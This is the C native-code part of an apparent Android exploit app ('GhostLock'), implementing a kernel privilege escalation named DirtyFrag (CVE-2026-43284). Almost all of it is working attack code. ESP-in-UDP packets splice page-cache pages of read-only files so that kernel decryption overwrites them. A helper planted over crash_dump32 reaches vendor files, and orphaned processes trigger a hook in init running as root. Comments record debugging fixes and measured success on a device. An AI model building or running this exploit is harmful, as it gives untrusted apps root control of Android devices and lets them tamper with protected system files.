/*
 * DirtyFrag probe (CVE-2026-43284): one ESP-in-UDP datagram whose ciphertext is
 * a *page-cache page of a file we only opened read-only*.
 *
 * Why this is an app-only primitive: the Security Association is installed by
 * the framework, not by us.  IpSecManager.buildTransportModeTransform() asks
 * netd/system_server to install it on loopback, and IpSecManager also owns the
 * UDP-encapsulation socket.  The app itself never needs CAP_NET_ADMIN -- which
 * is the whole point, because untrusted_app and shell both lack it and it is
 * outside their capability bounding sets.
 *
 * Layout of the 40-byte UDP payload (upstream exp.c:117):
 *      SPI(4) | Seq(4) | IV(16) | ciphertext(16)
 * The ciphertext is the file's current 16 bytes, spliced straight out of the
 * page cache, so the skb carries a foreign page as a frag.  The receive path
 * then decrypts in place (that is the bug) and the plaintext lands in the page
 * cache of a file we cannot write.
 *
 * The IV is computed on the Java side (javax.crypto does the AES block), so
 * this file stays a pure "put these bytes on the wire" helper.
 */
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <jni.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <unistd.h>

#define TAG "GhostLockDF"

#include <android/log.h>
#define LOGI(...) __android_log_print(ANDROID_LOG_INFO, TAG, __VA_ARGS__)
#define LOGE(...) __android_log_print(ANDROID_LOG_ERROR, TAG, __VA_ARGS__)

/* One datagram: header from user memory, ciphertext from the file's page. */
static int send_one(int sk, int file_fd, off_t off, const uint8_t hdr[24]) {
    int p[2];
    if (pipe(p) < 0) return -10;

    struct iovec iov = { .iov_base = (void *) hdr, .iov_len = 24 };
    if (vmsplice(p[1], &iov, 1, SPLICE_F_GIFT) != 24) {
        LOGE("vmsplice: %s", strerror(errno));
        close(p[0]); close(p[1]);
        return -11;
    }
    // off64_t, NOT off_t.  bionic's splice() takes off64_t*; on armeabi-v7a
    // off_t is 32-bit, so passing &off_t hands the kernel 8 bytes where 4 of
    // them are stack garbage -- measured as splice() -> EINVAL (garbage offset)
    // or n=0 (accidental EOF) for every file, which read like a filesystem that
    // cannot splice.  Caught by building the same call as a standalone binary
    // and watching the compiler warn about incompatible pointer types.
    off64_t o = (off64_t) off;
    if (splice(file_fd, &o, p[1], NULL, 16, SPLICE_F_MOVE) != 16) {
        LOGE("splice file->pipe: %s", strerror(errno));
        close(p[0]); close(p[1]);
        return -12;
    }
    ssize_t n = splice(p[0], NULL, sk, NULL, 40, 0);
    close(p[0]); close(p[1]);
    if (n != 40) {
        LOGE("splice pipe->udp: %zd (%s)", n, strerror(errno));
        return -13;
    }
    return 0;
}

JNIEXPORT jint JNICALL
Java_io_github_ghostlock_dace_DirtyFrag_nativeSendEsp(
        JNIEnv *env, jclass cls, jint encap_port, jint spi, jint sender_port,
        jstring path, jint offset, jint seq, jbyteArray iv) {
    (void) cls;
    const char *p = (*env)->GetStringUTFChars(env, path, NULL);
    if (p == NULL) return -1;
    jsize ivlen = (*env)->GetArrayLength(env, iv);
    if (ivlen != 16) {
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -2;
    }
    jbyte *ivb = (*env)->GetByteArrayElements(env, iv, NULL);

    int file_fd = open(p, O_RDONLY | O_CLOEXEC);
    if (file_fd < 0) {
        LOGE("open %s: %s", p, strerror(errno));
        (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -3;
    }

    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk < 0) {
        LOGE("socket: %s", strerror(errno));
        close(file_fd);
        (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -4;
    }
    int one = 1;
    setsockopt(sk, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);

    struct sockaddr_in src;
    memset(&src, 0, sizeof src);
    src.sin_family = AF_INET;
    src.sin_port = htons((uint16_t) sender_port);
    src.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(sk, (struct sockaddr *) &src, sizeof src) < 0)
        LOGI("bind :%d failed: %s (continuing)", sender_port, strerror(errno));

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t) encap_port);
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sk, (struct sockaddr *) &dst, sizeof dst) < 0) {
        LOGE("connect :%d: %s", encap_port, strerror(errno));
        close(sk); close(file_fd);
        (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return -5;
    }

    uint8_t hdr[24];
    uint32_t a_spi = htonl((uint32_t) spi);
    uint32_t a_seq = htonl((uint32_t) seq);
    memcpy(hdr + 0, &a_spi, 4);
    memcpy(hdr + 4, &a_seq, 4);
    memcpy(hdr + 8, ivb, 16);

    int rc = send_one(sk, file_fd, (off_t) offset, hdr);

    close(sk);
    close(file_fd);
    (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
    (*env)->ReleaseStringUTFChars(env, path, p);
    if (rc == 0) LOGI("sent spi=%u encap=%d sender=%d off=%d", (unsigned) spi,
                      encap_port, sender_port, offset);
    return rc;
}

/* ---- crash_dump bridge (steps 2 and 3) -----------------------------------
 *
 * Everything above writes into a file this app can open itself.  vendor_file is
 * different: untrusted_app is denied on it, so the page that must end up in the
 * socket cannot be produced by us at all.  Upstream's answer is to put a small
 * static ELF ("splicehelper") at offset 0 of crash_dump32: the file keeps its
 * crash_dump_exec label, so exec'ing it lands in the crash_dump domain, which is
 * allowed to open vendor_file.  The helper then either reads 16 bytes and writes
 * them to fd 0, or splices 16 bytes of the vendor file into fd 1.
 *
 * The helper is aarch64, ET_EXEC, no PT_INTERP -- the kernel loads it directly,
 * so the 32-bit userspace is irrelevant.  Its argv contract is upstream's:
 *     argv[0] = "crashdump64" (never parsed)
 *     argv[1] = decimal file offset
 *     argv[2] = target path
 *     argv[3] = "r" in read mode, absent in splice mode
 *
 * We fork()/waitpid() rather than vfork(CLONE_VFORK|CLONE_VM): the parent has to
 * hold still until the helper has put its 16 bytes in the pipe anyway, and a
 * plain fork from a JVM thread is one less way to deadlock.  The child touches
 * nothing but dup2/execv/_exit.
 */
#include <sys/wait.h>

static int run_helper(const char *helper, const char *target, long offset,
                      int pipe_fd, int read_mode) {
    char offstr[24];
    snprintf(offstr, sizeof offstr, "%ld", offset);

    pid_t pid = fork();
    if (pid < 0) {
        LOGE("fork: %s", strerror(errno));
        return -errno;
    }
    if (pid == 0) {
        if (dup2(pipe_fd, read_mode ? 0 : 1) < 0) _exit(1);
        char *argv[5];
        argv[0] = (char *) "crashdump64";
        argv[1] = offstr;
        argv[2] = (char *) target;
        argv[3] = read_mode ? (char *) "r" : NULL;
        argv[4] = NULL;
        execv(helper, argv);
        _exit(127);
    }

    int st = 0;
    while (waitpid(pid, &st, 0) < 0) {
        if (errno != EINTR) return -errno;
    }
    if (!WIFEXITED(st)) {
        LOGI("helper died: status=0x%x", st);
        return -1000 - (WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    }
    return WEXITSTATUS(st);
}

/* 16 bytes of a vendor_file at `offset`, read in the crash_dump domain.
 * Returns null on failure; the reason is in logcat.  Exit codes 1/2/3 are
 * upstream's and mean: open failed / read short / write to pipe short. */
JNIEXPORT jbyteArray JNICALL
Java_io_github_ghostlock_dace_DirtyFrag_nativeReadViaHelper(
        JNIEnv *env, jclass cls, jstring helper, jstring target, jint offset) {
    (void) cls;
    const char *h = (*env)->GetStringUTFChars(env, helper, NULL);
    const char *t = (*env)->GetStringUTFChars(env, target, NULL);
    jbyteArray out = NULL;

    int p[2];
    if (h && t && pipe(p) == 0) {
        int rc = run_helper(h, t, offset, p[1], 1);
        close(p[1]);
        if (rc == 0) {
            uint8_t buf[16];
            ssize_t n = read(p[0], buf, 16);
            if (n == 16) {
                out = (*env)->NewByteArray(env, 16);
                if (out) (*env)->SetByteArrayRegion(env, out, 0, 16, (const jbyte *) buf);
            } else {
                LOGI("bridge read at %d: %zd bytes", offset, n);
            }
        } else {
            LOGI("bridge read at %d: helper rc=%d", offset, rc);
        }
        close(p[0]);
    } else if (h && t) {
        LOGE("pipe: %s", strerror(errno));
    }

    if (t) (*env)->ReleaseStringUTFChars(env, target, t);
    if (h) (*env)->ReleaseStringUTFChars(env, helper, h);
    return out;
}

/* One ESP datagram whose ciphertext is a page of `target`, with the page
 * supplied by the helper (the app cannot open the file).
 * Same 40-byte layout as send_one(): SPI | Seq | IV | ciphertext. */
JNIEXPORT jint JNICALL
Java_io_github_ghostlock_dace_DirtyFrag_nativeSendEspViaHelper(
        JNIEnv *env, jclass cls, jint encap_port, jint spi, jint sender_port,
        jstring helper, jstring target, jint offset, jint seq, jbyteArray iv) {
    (void) cls;
    const char *h = (*env)->GetStringUTFChars(env, helper, NULL);
    const char *t = (*env)->GetStringUTFChars(env, target, NULL);
    if (!h || !t) return -1;

    jsize ivlen = (*env)->GetArrayLength(env, iv);
    if (ivlen != 16) {
        (*env)->ReleaseStringUTFChars(env, target, t);
        (*env)->ReleaseStringUTFChars(env, helper, h);
        return -2;
    }
    jbyte *ivb = (*env)->GetByteArrayElements(env, iv, NULL);
    int rc = 0;

    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk < 0) { rc = -4; goto out; }
    int one = 1;
    setsockopt(sk, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);

    struct sockaddr_in src;
    memset(&src, 0, sizeof src);
    src.sin_family = AF_INET;
    src.sin_port = htons((uint16_t) sender_port);
    src.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(sk, (struct sockaddr *) &src, sizeof src) < 0)
        LOGI("bind :%d failed: %s (continuing)", sender_port, strerror(errno));

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t) encap_port);
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sk, (struct sockaddr *) &dst, sizeof dst) < 0) {
        LOGE("connect :%d: %s", encap_port, strerror(errno));
        rc = -5; goto out_sk;
    }

    int p[2];
    if (pipe(p) < 0) { rc = -10; goto out_sk; }

    uint8_t hdr[24];
    uint32_t a_spi = htonl((uint32_t) spi);
    uint32_t a_seq = htonl((uint32_t) seq);
    memcpy(hdr + 0, &a_spi, 4);
    memcpy(hdr + 4, &a_seq, 4);
    memcpy(hdr + 8, ivb, 16);
    struct iovec iov = { .iov_base = hdr, .iov_len = 24 };
    if (vmsplice(p[1], &iov, 1, SPLICE_F_GIFT) != 24) {
        LOGE("vmsplice: %s", strerror(errno));
        rc = -11; goto out_pipe;
    }

    int hrc = run_helper(h, t, offset, p[1], 0);
    if (hrc != 0) {
        LOGE("helper splice at %d: rc=%d", offset, hrc);
        rc = -14; goto out_pipe;
    }
    // Read end -> socket: the 16 bytes the helper spliced in are still a page
    // reference, which is exactly the frag the kernel will decrypt into.
    ssize_t n = splice(p[0], NULL, sk, NULL, 40, 0);
    if (n != 40) {
        LOGE("splice pipe->udp: %zd (%s)", n, strerror(errno));
        rc = -13;
    }

out_pipe:
    close(p[0]); close(p[1]);
out_sk:
    close(sk);
out:
    (*env)->ReleaseByteArrayElements(env, iv, ivb, JNI_ABORT);
    (*env)->ReleaseStringUTFChars(env, target, t);
    (*env)->ReleaseStringUTFChars(env, helper, h);
    // Every 16th block only: 733 lines of this would push the summary of the
    // whole run out of the 64 KB log buffer, which is exactly what happened on
    // 2026-11-05 21:24 -- the run ended and there was nothing left to read.
    if (rc == 0 && (offset & 0x3ff) == 0)
        LOGI("bridge sent spi=%u encap=%d off=%d", (unsigned) spi, encap_port, offset);
    return rc;
}

/* Upstream's createOrphanProcess(): the grandchild is reparented to init, and
 * its exit is what makes init's main thread (uid 0, tid 1) run a streamed
 * LOG(...) -- i.e. the function our hook sits in.  Without this the hook only
 * fires when init happens to log on its own, which on a quiet watch can be many
 * minutes.  Measured 2026-11-05 19:54: without it, nothing for 88 minutes;
 * with it, /dev/df appeared within 4 s. */
JNIEXPORT jint JNICALL
Java_io_github_ghostlock_dace_DirtyFrag_nativeSpawnOrphan(JNIEnv *env, jclass cls) {
    (void) env; (void) cls;
    pid_t pid = fork();
    if (pid < 0) return -errno;
    if (pid == 0) {
        pid_t grandchild = fork();
        if (grandchild == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    int st = 0;
    while (waitpid(pid, &st, 0) < 0 && errno == EINTR) { }
    return 0;
}
